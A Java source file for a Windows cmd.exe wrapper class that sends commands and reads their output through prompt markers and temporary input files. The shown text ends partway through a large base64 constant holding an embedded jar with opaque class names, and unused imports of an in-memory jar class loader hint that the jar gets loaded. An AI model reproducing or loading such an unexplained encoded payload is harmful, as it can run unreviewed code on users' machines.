package com.codejune.shell;

import com.codejune.Shell;
import com.codejune.core.BaseException;
import com.codejune.core.Closeable;
import com.codejune.core.Encoding;
import com.codejune.core.classinfo.MemoryJarClassLoader;
import com.codejune.core.util.Base64Util;
import com.codejune.core.util.StringUtil;
import java.io.*;
import java.lang.reflect.Method;
import java.nio.charset.Charset;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.UUID;
import java.util.regex.Pattern;

/**
 * LocalShell
 *
 * @author ZJ
 */
public final class WindowsShell extends Shell {

    private final String intDirectory;

    private Process process;

    private BufferedReader inputStreamReader;

    private BufferedWriter bufferedWriter;

    private final String promptId = UUID.randomUUID().toString();

    private final String promptMarker = "\033" + this.promptId;

    private final String inputFileVariable = "__CJ_INPUT_" + this.promptId;

    private final Path inputFile = Path.of(System.getProperty("java.io.tmpdir"), this.inputFileVariable + ".cmd");

    private Charset consoleCharset;

    private static final String NEW_LINE = "\r\n";

    private static final String CONTINUATION_PROMPT = "More? ";

    private static final Pattern CODE_PAGE = Pattern.compile("[0-9]+\\s*$");

    private static final Pattern NON_ASCII = Pattern.compile("[^\\x00-\\x7f]+");

    public WindowsShell(String intDirectory) {
        this.intDirectory = intDirectory;
    }

    public WindowsShell() {
        this(null);
    }

    @Override
    public void init() {
        if (this.process != null) {
            return;
        }
        ProcessBuilder processBuilder = new ProcessBuilder("cmd.exe", "/D");
        String prompt = processBuilder.environment().getOrDefault("PROMPT", "$P$G");
        processBuilder.environment().put("PROMPT", "$E" + this.promptId + prompt + "$E" + this.promptId);
        processBuilder.environment().put(this.inputFileVariable, this.inputFile.toString());
        processBuilder.redirectErrorStream(true);
        if (!StringUtil.isEmpty(this.intDirectory)) {
            processBuilder.directory(new File(this.intDirectory));
        }
        try {
            this.consoleCharset = this.readConsoleCharset();
            this.process = processBuilder.start();
            this.inputStreamReader = new BufferedReader(new InputStreamReader(this.process.getInputStream(), this.consoleCharset));
            this.bufferedWriter = new BufferedWriter(new OutputStreamWriter(this.process.getOutputStream(), this.consoleCharset));
            this.readThroughPromptMarker(true);
            this.readThroughPromptMarker(true);
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    @Override
    public synchronized String command(String command) {
        this.init();
        String[] lines = command.split("\\r\\n|\\r|\\n", -1);
        StringBuilder result = new StringBuilder();
        try {
            CommandInput input = this.prepareInput(lines);
            boolean showPrompt = input.clearVariables().isEmpty();
            int nextLine = 0;
            while (nextLine < lines.length && this.process.isAlive()) {
                String firstLine = lines[nextLine];
                String wireLine = input.lines()[nextLine++];
                String id = UUID.randomUUID().toString();
                String start = "__CMD_START_" + id + "__";
                String end = "__CMD_END_" + id + "__";
                String body = firstLine.isBlank() || firstLine.stripLeading().startsWith(":") ? "rem" : wireLine;
                String prefix = "for %# in (start run end) do @if %#==start (echo(" + start
                        + ") else if %#==end (echo(" + end + ") else ";
                this.writeLine(prefix + body);
                this.awaitEcho(prefix, firstLine, showPrompt);
                showPrompt = true;
                String startLine = start + NEW_LINE;
                boolean promptAlreadyRead = false;
                String chunk;
                while ((chunk = this.readChunk(true)) != null && !chunk.equals(startLine)) {
                    if (this.isPrompt(chunk)) {
                        this.publish(chunk);
                        this.readThroughPromptMarker(true);
                        promptAlreadyRead = true;
                        break;
                    }
                    if (chunk.equals(CONTINUATION_PROMPT)) {
                        this.publish(chunk);
                        String continuation = null;
                        if (nextLine < lines.length) {
                            continuation = lines[nextLine];
                            this.writeLine(input.lines()[nextLine++]);
                        }
                        String echo = this.readChunk(false);
                        if (echo != null) {
                            this.publish(continuation == null ? echo : continuation + NEW_LINE);
                        }
                    } else {
                        this.append(result, chunk);
                    }
                }
                String clearVariables = nextLine == lines.length ? input.clearVariables() : "";
                if (startLine.equals(chunk) && this.readCommandOutput(result, end + NEW_LINE, true)) {
                    this.finishCommand(id, clearVariables, false);
                } else if (promptAlreadyRead && !clearVariables.isEmpty()) {
                    this.finishCommand(id, clearVariables, true);
                }
            }
            return result.toString().replace(NEW_LINE, "\n");
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    @Override
    public void close() {
        Closeable.closeNoError(this.inputStreamReader);
        Closeable.closeNoError(this.bufferedWriter);
        if (this.process != null) {
            this.process.destroy();
        }
    }

    /**
     * 异步执行
     *
     * @param command command
     * */
    public void asyncCommand(String command) {
        this.init();
        try {
            this.writeLine(command);
        } catch (IOException e) {
            throw new BaseException(e);
        }
    }

    private Charset readConsoleCharset() throws IOException {
        Process codePageProcess = new ProcessBuilder("cmd.exe", "/D", "/C", "chcp")
                .redirectErrorStream(true)
                .start();
        try (InputStream output = codePageProcess.getInputStream()) {
            String response = new String(output.readAllBytes(), StandardCharsets.US_ASCII);
            var codePage = CODE_PAGE.matcher(response);
            if (codePage.find()) {
                String number = codePage.group().strip();
                if (number.equals("65001")) {
                    return StandardCharsets.UTF_8;
                }
                if (Charset.isSupported("cp" + number)) {
                    return Charset.forName("cp" + number);
                }
                if (Charset.isSupported("windows-" + number)) {
                    return Charset.forName("windows-" + number);
                }
            }
            return Encoding.NATIVE;
        } finally {
            codePageProcess.destroy();
        }
    }

    private CommandInput prepareInput(String[] lines) throws IOException {
        String[] wireLines = lines.clone();
        StringBuilder assignments = new StringBuilder();
        StringBuilder clearVariables = new StringBuilder();
        int variableIndex = 0;
        String variablePrefix = "__CJ_" + this.promptId.substring(0, 8) + "_";
        for (int i = 0; i < lines.length; i++) {
            var matcher = NON_ASCII.matcher(lines[i]);
            if (!matcher.find()) {
                continue;
            }
            StringBuilder wireLine = new StringBuilder();
            do {
                String variable = variablePrefix + variableIndex++;
                assignments.append("@set \"").append(variable).append('=').append(matcher.group()).append('"').append(NEW_LINE);
                clearVariables.append("@set \"").append(variable).append("=\" & ");
                matcher.appendReplacement(wireLine, "%" + variable + "%");
            } while (matcher.find());
            matcher.appendTail(wireLine);
            wireLines[i] = wireLine.toString();
        }
        if (!assignments.isEmpty()) {
            this.loadInputFragments(assignments.toString());
        }
        return new CommandInput(wireLines, clearVariables.toString());
    }

    private void loadInputFragments(String assignments) throws IOException {
        String marker = "__CMD_INPUT_" + UUID.randomUUID() + "__";
        String loader = "\"%" + this.inputFileVariable + "%\" & @echo(" + marker;
        Files.createFile(this.inputFile);
        try {
            Files.writeString(this.inputFile, assignments, this.consoleCharset);
            this.writeLine(loader);
            this.awaitEcho(loader, null, true);
            StringBuilder output = new StringBuilder();
            if (!this.readCommandOutput(output, marker + NEW_LINE, false) || !output.isEmpty()) {
                throw new IOException("Could not load Unicode cmd input: " + output);
            }
        } finally {
            Files.deleteIfExists(this.inputFile);
        }
    }

    private record CommandInput(String[] lines, String clearVariables) {}

    private boolean readCommandOutput(StringBuilder result, String end, boolean publish) throws IOException {
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            boolean atEnd = chunk.endsWith(end);
            String output = atEnd ? chunk.substring(0, chunk.length() - end.length()) : chunk;
            result.append(output.replace(this.promptMarker, ""));
            if (publish) {
                this.publish(output);
            }
            if (atEnd) {
                return true;
            }
        }
        return false;
    }

    private void finishCommand(String id, String clearVariables, boolean promptAlreadyRead) throws IOException {
        String probe = clearVariables + "@rem " + id;
        this.writeLine(probe);
        boolean promptEnded = this.awaitEcho(probe, null, true);
        if (promptEnded || promptAlreadyRead) {
            this.readThroughPromptMarker(false);
            this.readThroughPromptMarker(false);
        }
    }

    private static final String SPLIT = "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